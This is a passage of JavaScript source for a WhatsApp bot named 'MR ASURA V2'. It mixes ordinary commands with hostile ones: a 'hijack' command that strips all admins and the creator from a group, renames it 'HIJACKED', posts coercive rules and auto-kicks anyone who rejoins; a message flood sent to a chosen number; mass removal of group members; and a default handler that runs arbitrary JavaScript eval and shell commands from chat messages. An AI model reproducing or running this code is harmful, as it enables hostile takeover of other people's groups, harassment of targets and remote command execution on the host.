            return m.quoted.reply(txt);
        } else {
            return asura.sendMessage(m.chat, { text: txt, quoted: m });
        }
    };

    if (isban) return quotedReply('RECENTLY BANNED FROM ACCESSING THIS BOT');

    if (!m.quoted)
        return quotedReply(`Reply to an *image or video* with command ${prefix + command}`);

    const quoted = m.quoted;
    const mime = quoted.mimetype || '';

    // --- IMAGE ---
    if (/image/.test(mime)) {
        let media = await quoted.download();
        let encmedia = await asura.sendImageAsSticker(m.chat, media, m, {
            packname: global.packname,
            author: global.author
        });
        fs.unlinkSync(encmedia);
        return;

    // --- VIDEO ---
    } else if (/video/.test(mime)) {

        if ((quoted.msg || quoted).seconds > 11)
            return quotedReply('Video too long. Max 10 seconds.');

        let media = await quoted.download();
        let encmedia = await asura.sendVideoAsSticker(m.chat, media, m, {
            packname: global.packname,
            author: global.author
        });
        fs.unlinkSync(encmedia);
        return;

    } else {
        return quotedReply(`Send an *image or short video* with ${prefix + command}\n(1–9 seconds only)`);
    }
}
// 

break;
case 'hijackonholdfornow': {
  if (!isCreator) return reply("Sorry, owner only") 
  if (!m.isGroup) {
    reply('This command can only be used in groups!');
    return;
  }

  const botNumber = demmy.user.id || demmy.user.jid.split(':')[0]; // Bot's JID
  const botDeployer = m.sender; // Dynamically use the deployer's JID
  const groupMetadata = await asura.groupMetadata(m.chat);
  const participants = groupMetadata.participants;

  const isAdmins = participants.some(participant => participant.id === m.sender && participant.admin);
  if (!isAdmins) {
    reply('Only group admins can use this command!');
    return;
  }

  const creator = groupMetadata.owner; // Group creator's JID
  const admins = participants.filter(participant => participant.admin === 'admin' || participant.admin === 'superadmin');

  // Avoid removing the bot and deployer's JID
  for (let admin of admins) {
    if (admin.id !== botNumber && admin.id !== botDeployer) { // Exclude bot and deployer
      try {
        await asura.groupParticipantsUpdate(m.chat, [admin.id], 'remove');
        reply(`🔥 Removed admin: @${admin.id.split('@')[0]}`);
      } catch (err) {
        console.log(`Failed to remove admin: ${admin.id}`);
        reply(`Error: Could not remove admin @${admin.id.split('@')[0]}.`);
      }
    }
  }

  // Attempt to remove the group creator (if the creator isn't the bot or deployer)
  if (creator && creator !== botDeployer && creator !== botNumber) { // Exclude bot and deployer
    try {
      await asura.groupParticipantsUpdate(m.chat, [creator], 'remove');
      reply(`🔥 Successfully removed the group creator: @${creator.split('@')[0]}`);
    } catch (error) {
      console.error(`Error removing group creator: ${error}`);
      reply('⚠️ Could not remove the creator. Restricting their activity instead.');

      // Restrict messages for the creator
      try {
        await asura.groupSettingUpdate(m.chat, 'announcement');
        reply('🚫 Group switched to admins-only mode to restrict the creator.');
      } catch (restrictError) {
        console.log(`Error restricting creator: ${restrictError}`);
      }
    }
  }

  // Change group name
  try {
    await asura.groupUpdateSubject(m.chat, '𝐇𝐈𝐉𝐀𝐂𝐊𝐄𝐃 😈');
    reply('👑 Group name changed to 𝐇𝐈𝐉𝐀𝐂𝐊𝐄𝐃 😈! ');
  } catch (error) {
    console.error(`Error changing group name: ${error}`);
    reply('⚠️ Could not change group name.');
  }

  // Change group description
    // Change group description
  try {
    await asura.groupUpdateDescription(m.chat, `Welcome to 𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 Hijacked gc 

This group has been hijacked by 𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 All members are required to obey the rules and respect the hierarchy.

**𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 𝚁𝚄𝙻𝙴𝚂 :**

1. Absolute Obedience: Obey without question.
3. No Disrespect: No disrespect will be tolerated.
4. No Sharing of Group Content: All content shared within the group is proprietary.
5. Zero Tolerance for Betrayal: Any betrayal will be dealt with swiftly and severely.
6. Mandatory Participation: All members must participate in group activities.
7. No External Links or Invites: No external links or invites allowed.
8. Respect the Hierarchy: Respect the hierarchy of the group.
9. No Spam or Self-Promotion: No spam or self-promotion allowed.
10. 𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 is Always Right: In all matters, 𝙼𝚁.𝙰𝚂𝚄𝚁𝙰'𝚜 decision is final.

**Consequences of Breaking the Rules:**

* First offense: Warning and temporary removal
* Second offense: Permanent removal
* Third offense: Public shaming and ridicule

By joining this group, you acknowledge that you have read, understand, and will abide by these rules.`);
    reply('📝 Group description changed!');
  } catch (error) {
    console.error(`Error changing group description: ${error}`);
    reply('⚠️ Could not change group description.');
  }

  // Lock group
  try {
    await asura.groupSettingUpdate(m.chat, 'locked');
    reply('🔒 Group locked!');
  } catch (error) {
    console.error(`Error locking group: ${error}`);
    reply('⚠️ Could not lock group.');
  }

  // Set up a list to track participants who have already been kicked
  let kickedParticipants = [];

  // Watch for rejoining participants (creator or removed admins)
  asura.ev.on('group-participants.update', async (update) => {
    const rejoiningParticipants = update.participants;

    for (let participant of rejoiningParticipants) {
      // Ensure we only kick the creator or removed admins once
      if ((participant === creator || admins.some(admin => admin.id === participant)) && !kickedParticipants.includes(participant)) {
        try {
          await asura.groupParticipantsUpdate(m.chat, [participant], 'remove');
          reply(`P̞̝̾ͤ͜͡💥͇͇̗͙̘͈̜̝💥͔̬͢͡U͡💥̜̞̬͈̭̪͎̠͖̥͕̫ͤ̄͜💥̷͓͠𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 ⃟⃟💥 Auto-kicked rejoining participant: @${participant.split('@')[0]}`);
          kickedParticipants.push(participant);
        } catch (error) {
          console.error(`Error auto-kicking participant: ${error}`);
        }
      }
    }
  });
}
break
 case 'clearbugs': {
if (!isCreator) return reply(`Sorry, owner only`)
if (!q) return reply(`Example:\n ${prefix + command} 234xxx`)
target = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : q.replace(/[^0-9]/g,'')+"@s.whatsapp.net"
asura.sendMessage(target, {text: `\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n`})
}
break;
  
// =================CLEAR BUG ENDED ================= //
//===========================================
case "credits": {
let tqtoo = `
\`➢ Thanks To\`
➯ 𝙳𝙴𝚅 > ℓσя∂ вяσкєи
➯ 𝚂𝚄𝙿𝙿𝙾𝚁𝚃 > 𝕮𝖞𝖕𝖙𝖔 𝕷𝖔𝖗𝖉
➯ 𝚂𝚄𝙿𝙿𝙾𝚁𝚃 > ʟᴏʀᴅ ᴅᴇᴍᴍʏ
➯ 𝚂𝚄𝙿𝙿𝙾𝚁𝚃 > 𝕃𝕆ℝ𝔻 𝕋𝕆𝕆𝕃𝕊`
let buttons = [
{ buttonId: ".owner", buttonText: { displayText: "𝙲𝙾𝙽𝚃𝙰𝙲𝚃 𝙳𝙴𝚅" } }, 
{ buttonId: ".menu", buttonText: { displayText: "𝙱𝙰𝙲𝙺 𝚃𝙾 𝙼𝙴𝙽𝚄" } }
];
let buttonMessage = {
image: { url: `https://files.catbox.moe/zd1y4h.jpeg` },
gifPlayback: false,
caption: tqtoo,
contextInfo: {
	forwardingScore: 999,
	isForwarded: true,
	forwardedNewsletterMessageInfo: {
		newsletterJid: "120363421188610780@newsletter",
		newsletterName: "¢ℓι¢к нєяє тσ fσℓℓσω ∂єν"
	}
},
footer: "αɾιɠαƚσυ",
buttons: buttons,
viewOnce: true,
headerType: 6
};
await asura.sendMessage(m.chat, buttonMessage, { quoted: m });
}
break;  
case 'script': {
    if (!isCreator) return
    let peler = `

> https://whatsapp.com/channel/0029Vb6IUY3DjiOXIUBhxl08
> https://t.me/Brokensshrine
Join channel for more update like MR ASURA v2

© Broken's Shrine`
    asura.sendMessage(m.chat, { 
        text: peler,
        contextInfo: {
            mentionedJid: [m.sender],
            isForwarded: true,
            externalAdReply: {
                showAdAttribution: false,
                renderLargerThumbnail: true,
                title: `𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 𝚅2`,
                body: `𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 𝚅2 𝙾𝙽𝙻𝙸𝙽𝙴, 𝙰𝚃 𝚈𝙾𝚄𝚁 𝚂𝙴𝚁𝚅𝙸𝙲𝙴`,
                mediaType: 1,
                thumbnailUrl: 'https://files.catbox.moe/zd1y4h.jpeg',
                thumbnail: ``,
                sourceUrl: `https://ℓσя∂.вяσкєи`
            }
        }
    }, { quoted: m });
};
break;    
case 'criptnotavaliable': {
    if (!isCreator) return
    let peler = `

ᴛʜɪs sᴄʀɪᴘᴛ ʜᴀs ʙᴇᴇɴ ᴡᴏʀᴋᴇᴅ ᴏɴ ʙʏ ᴊᴜx 2 ᴅᴇᴠs, sᴛɪʟʟ ᴡᴏʀᴋɪɴɢ ᴏɴ ɪᴛ, sᴜᴘᴘᴏʀᴛ ᴜs ʙʏ ғᴏʟʟᴏᴡɪɴɢ ᴏᴜʀ ᴄʜᴀɴɴᴇʟs

𝗠𝗔𝗜𝗡 𝗖𝗛𝗔𝗡𝗡𝗘𝗟
https://whatsapp.com/channel/0029Vb6IUY3DjiOXIUBhxl08

𝗠𝗮𝗶𝗻 𝘁𝗲𝗹𝗲 𝗰𝗵𝗮𝗻𝗻𝗲𝗹 
https://t.me/Brokensshrine`
    asura.sendMessage(m.chat, { 
        contextInfo: {
            mentionedJid: [m.sender],
            isForwarded: true,
            externalAdReply: {
                showAdAttribution: false,
                renderLargerThumbnail: true,
                title: `𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 𝚅2`,
                body: `𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 𝚅2 𝙸𝚂 𝙾𝙽𝙻𝙸𝙽𝙴, 𝙰𝚃 𝚈𝙾𝚄𝚁 𝚂𝙴𝚁𝚅𝙸𝙲𝙴`,
                mediaType: 1,
                thumbnailUrl: 'https://files.catbox.moe/zd1y4h.jpeg',
                thumbnail: ``,
                sourceUrl: `https://lord.broken`
            }
        }
    }, { quoted: m });
};
break;
//==========================================CASES CODED BY LORD BROKEN 
case 'delpremium': case 'delprem': {
    if (isban) return reply(' RECENTLY BANNED FROM ACCESSING THIS BOT');
    if (!isCreator) return m.reply(" Owner only!");
    if (!args[0]) return m.reply(`Usage: ${prefix + command} 234xxx`);

    let number = qtext.split("|")[0].replace(/[^0-9]/g, '');
    let ceknum = await asura.onWhatsApp(number + "@s.whatsapp.net");
    if (!ceknum.length) return m.reply("Invalid number!");

    let index = Premium.indexOf(number);
    if (index === -1) return m.reply("This user is not a premium member!");

    Premium.splice(index, 1);
    fs.writeFileSync('./system/premium.json', JSON.stringify(Premium));

asura.sendMessage(m.chat, { text: "Success! User removed as premium." }, { quoted: m });
}

break;
case 'addpremium': case 'addprem': {
    if (isban) return reply(' RECENTLY BANNED FROM ACCESSING THIS BOT');
    if (!isCreator) return m.reply(" Owner only!");
    if (!args[0]) return m.reply(`Usage: ${prefix + command} 234xxx`);

    let number = qtext.split("|")[0].replace(/[^0-9]/g, '');
    let ceknum = await asura.onWhatsApp(number + "@s.whatsapp.net");
    if (!ceknum.length) return m.reply("Invalid number!");

    Premium.push(number);
    fs.writeFileSync('./system/premium.json', JSON.stringify(Premium));

   asura.sendMessage(m.chat, { text: "Success! User added to premium." }, { quoted: m });
}
break;
case 'ping': {
    if (isban) return reply('RECENTLY BANNED FROM ACCESSING THIS BOT');

    const start = Date.now();

    // simple async action to measure delay
    await asura.sendMessage(m.chat, { text: '⏱️ Testing speed...' });

    const speed = Date.now() - start;

    const text =` 🌹 𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 𝙿𝙸𝙽𝙶: *${speed} ms*`;

    await asura.sendMessage(m.chat, {
        text,
        quoted: m
    });

    break;
}

case 'runtime':
case 'alive': {
    if (isban) return reply('RECENTLY BANNED FROM ACCESSING THIS BOT');
    let text =`🌹 𝙼𝚁.𝙰𝚂𝚄𝚁𝙰 𝙷𝙰𝚂 𝙱𝙴𝙴𝙽 𝙰𝙲𝚃𝙸𝚅𝙴 𝙵𝙾𝚁 ${runtime(process.uptime())}`;
    if (m.quoted) {
        await m.quoted.reply(text);
    } else {
         await asura.sendMessage(m.chat, { text, quoted: m });
    }

    break;
}

case 'addowner': case 'addown': {
    if (isban) return reply(' RECENTLY BANNED FROM ACCESSING THIS BOT');
    if (!isCreator) return m.reply("Owner only.");
    if (!args[0]) return m.reply(`Usage: ${command} 234xxx`);

    let number = qtext.replace(/[^0-9]/g, '');
    let checkNumber = await asura.onWhatsApp(number + "@s.whatsapp.net");
    if (!checkNumber.length) return m.reply("Invalid number!");

    owner.push(number);
    Premium.push(number);
    fs.writeFileSync('./system/owner.json', JSON.stringify(owner));
    fs.writeFileSync('./system/premium.json', JSON.stringify(Premium));

    asura.sendMessage(m.chat, { text: "Success! User added as owner." }, { quoted: m });
}
break;

case 'delowner': case 'delown': {
    if (isban) return reply(' RECENTLY BANNED FROM ACCESSING THIS BOT');
    if (!isCreator) return m.reply("Owner only.");
    if (!args[0]) return m.reply(`Usage: ${command} 234xxx`);

    let number = qtext.replace(/[^0-9]/g, '');

    let ownerIndex = owner.indexOf(number);
    if (ownerIndex === -1) return m.reply("This user is not an owner!");

    owner.splice(ownerIndex, 1);
    let premIndex = Premium.indexOf(number);
    if (premIndex !== -1) Premium.splice(premIndex, 1);

    fs.writeFileSync('./system/owner.json', JSON.stringify(owner));
    fs.writeFileSync('./system/premium.json', JSON.stringify(Premium));

asura.sendMessage(m.chat, { text: "Success! User removed as owner." }, { quoted: m });
}
break;
case 'public': {
    if (isban) return reply('RECENTLY BANNED FROM ACCESSING THIS BOT');
    if (!isCreator) return reply('OWNER ONLY ACCESS');
    global.isPublic = true;
    const text = `🩸Public Mode Enabled`;
    if (m.quoted) {
        await m.quoted.reply(text);
    } else {
        await asura.sendMessage(m.chat, { text, quoted: m });
    }

    break;
}
case 'private': {
    if (isban) return reply('RECENTLY BANNED FROM ACCESSING THIS BOT');
    if (!isCreator) return reply('OWNER ONLY ACCESS');

    global.isPublic = false;
    const text =`🌹Private Mode Enabled\nfor owner only`;

    if (m.quoted) {
        await m.quoted.reply(text);
    } else {
        await asura.sendMessage(m.chat, { text, quoted: m });
    }

    break;
}

case 'tagall': {
    // Plain text reply helper
    const quotedReply = async (txt) => {
        if (m.quoted) {
            return m.quoted.reply(txt); 
        } else {
            return asura.sendMessage(m.chat, { text: txt, quoted: m });
        }
    };

    if (isban) return quotedReply('RECENTLY BANNED FROM ACCESSING THIS BOT');
    if (!isCreator) return quotedReply("For my owner only.");
    if (!m.isGroup) return quotedReply(mess.group);

    const textMessage = args.join(" ") || "Hello";

    let teks =`🌹ASURA CALLS:\n> ${textMessage}\n\n`;

    const groupMetadata = await asura.groupMetadata(m.chat);
    const participants = groupMetadata.participants;

    for (let mem of participants) {
        teks += `🌹 @${mem.id.split("@")[0]}\n`;
    }

    return quotedReply(teks);

}
      break;
case 'kick': {

    const quotedReply = async (txt) => {
        return asura.sendMessage(m.chat, { 
            text: txt,
            quoted: m.quoted ? m.quoted : m
        });
    };

    if (isban) return quotedReply('RECENTLY BANNED FROM ACCESSING THIS BOT');
    if (!m.isGroup) return quotedReply(mess.only.group);
    if (!isAdmins) return quotedReply('Admins only!!');
    if (!isBotAdmins) return quotedReply('Bot must be admin!');

    let users;

    if (m.mentionedJid && m.mentionedJid[0]) {
        users = m.mentionedJid[0];
    } else if (m.quoted) {
        users = m.quoted.sender;
    } else {
        return quotedReply("Reply to the user you want to kick.");
    }

    await asura.groupParticipantsUpdate(m.chat, [users], 'remove');

    let text =` ✔️ REMOVED USER @${users.split("@")[0]}`;

    return quotedReply(text);
}
break;
      
  case 'kicisvmll': {
    if (isban) return reply('RECENTLY BANNED FROM ACCESSING THIS BOT');
    if (!isCreator) return reply("Owner only.");
    if (!m.isGroup) return reply(mess.group);
    if (!isBotAdmins) return reply(mess.botAdmin);
    if (!isAdmins) return reply(mess.admin);

    let users = participants.filter(u => !areJidsSameUser(u.id, asura.user.id));
    let kickedUser = [];

    for (let user of users) {
        if (!user.admin && user.id.endsWith("@s.whatsapp.net")) {
            kickedUser.push(user.id);
            await sleep(1000); // prevent instant flood ban
        }
    }

    if (kickedUser.length < 1)
        return reply("Nobody available to kick except bot & owner.");

    await asura.groupParticipantsUpdate(m.chat, kickedUser, "remove");
    await sleep(2000);

    const text = `✔️ 𝚁𝙴𝙼𝙾𝚅𝙴𝙳 𝚄𝚂𝙴𝚁 :\n${kickedUser.map(v => "@" + v.split("@")[0]).join(", ")}`;

    if (m.quoted) {
        await m.quoted.reply(text, { mentions: kickedUser });
    } else {
        await asura.sendMessage(m.chat, { text, quoted: m, mentions: kickedUser });
    }

    break;
}    

case 'devisoonnotnow': {
    if (isban) return reply('RECENTLY BANNED FROM ACCESSING THIS BOT');

    let target;
    if (m.mentionedJid && m.mentionedJid[0]) {
        target = m.mentionedJid[0];
    } else if (m.quoted) {
        target = m.quoted.sender;
    } else {
        target = m.sender;
    }

    let userInfo = store.presences[target];
    let deviceInfo = "Unknown Device";

    if (userInfo) {
        const keys = Object.keys(userInfo);
        if (keys.length && userInfo[keys[0]].platform) {
            deviceInfo = userInfo[keys[0]].platform;
        }
    }

    const text = `📱 *Device Info Found:*\n@${target.split("@")[0]} is using: *${deviceInfo}*`;

    await asura.sendMessage(m.chat, {
        text,
        quoted: m.quoted ? m.quoted : m, // 👈 Always safe
        mentions: [target]
    });

    break;
}

default:
if (budy.startsWith('<')) {
if (!isCreator) return;
function Return(sul) {
sat = JSON.stringify(sul, null, 2)
bang = util.format(sat)
if (sat == undefined) {
bang = util.format(sul)}
return m.reply(bang)}
try {
m.reply(util.format(eval(`(async () => { return ${budy.slice(3)} })()`)))
} catch (e) {
m.reply(String(e))}}
if (budy.startsWith('>')) {
if (!isCreator) return;
try {
let evaled = await eval(budy.slice(2))
if (typeof evaled !== 'string') evaled = require('util').inspect(evaled)
await m.reply(evaled)
} catch (err) {
await m.reply(String(err))
}
}
if (budy.startsWith('$')) {
if (!isCreator) return;
require("child_process").exec(budy.slice(2), (err, stdout) => {
if (err) return m.reply(`${err}`)
if (stdout) return m.reply(stdout)
})
}
}
} catch (err) {
console.log(require("util").format(err));
}
}
let file = require.resolve(__filename)
require('fs').watchFile(file, () => {
require('fs').unwatchFile(file)
console.log('\x1b[0;32m'+__filename+' \x1b[1;32mupdated!\x1b[0m')
delete require.cache[file]
require(file)
})